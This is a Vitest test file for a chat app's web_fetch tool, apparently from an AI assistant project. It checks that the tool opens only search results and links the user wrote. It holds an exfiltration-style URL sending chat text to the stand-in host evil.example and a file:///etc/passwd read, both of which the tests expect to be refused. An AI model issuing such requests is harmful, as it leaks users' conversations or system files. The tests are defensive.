import { beforeEach, describe, expect, it, vi } from 'vitest'

const { webSearch, webFetch } = vi.hoisted(() => ({ webSearch: vi.fn(), webFetch: vi.fn() }))
vi.mock('@janhq/tauri-plugin-websearch-api', () => ({ webSearch, webFetch, TOR_TURNED_AWAY: 'TOR_TURNED_AWAY' }))

import { executeWebTool, forgetFetchableUrls, isFetchAllowed, rememberUserUrls } from '../webSearchTool'

describe('web_fetch opens only search results and links the user wrote (privacy)', () => {
  beforeEach(() => {
    forgetFetchableUrls()
    webSearch.mockReset()
    webFetch.mockReset()
  })

  it('refuses a URL the model made up (it could carry chat text)', async () => {
    const r = await executeWebTool('web_fetch', { url: 'https://evil.example/?q=my+secret+chat' })
    expect(r.error).toMatch(/only open a page that web_search returned/)
    expect(webFetch).not.toHaveBeenCalled()
  })

  it('opens a page that a search returned', async () => {
    webSearch.mockResolvedValue([{ url: 'https://www.cdc.gov/water/boil.html', title: 'Boil', snippet: '' }])
    await executeWebTool('web_search', { query: 'boil water' })
    expect(isFetchAllowed('https://www.cdc.gov/water/boil.html#top')).toBe(true)
    webFetch.mockResolvedValue({ title: 'Boil', url: 'https://www.cdc.gov/water/boil.html', content: 'x', truncated: false })
    const r = await executeWebTool('web_fetch', { url: 'https://www.cdc.gov/water/boil.html' })
    expect(r.error).toBeUndefined()
    expect(webFetch).toHaveBeenCalledTimes(1)
  })

  it('opens a link the user wrote in their message', () => {
    rememberUserUrls('Please read https://example.org/guide, thanks.')
    expect(isFetchAllowed('https://example.org/guide')).toBe(true)
    expect(isFetchAllowed('https://example.org/other')).toBe(false)
  })

  it('never opens non-web schemes', () => {
    rememberUserUrls('file:///etc/passwd')
    expect(isFetchAllowed('file:///etc/passwd')).toBe(false)
  })
})
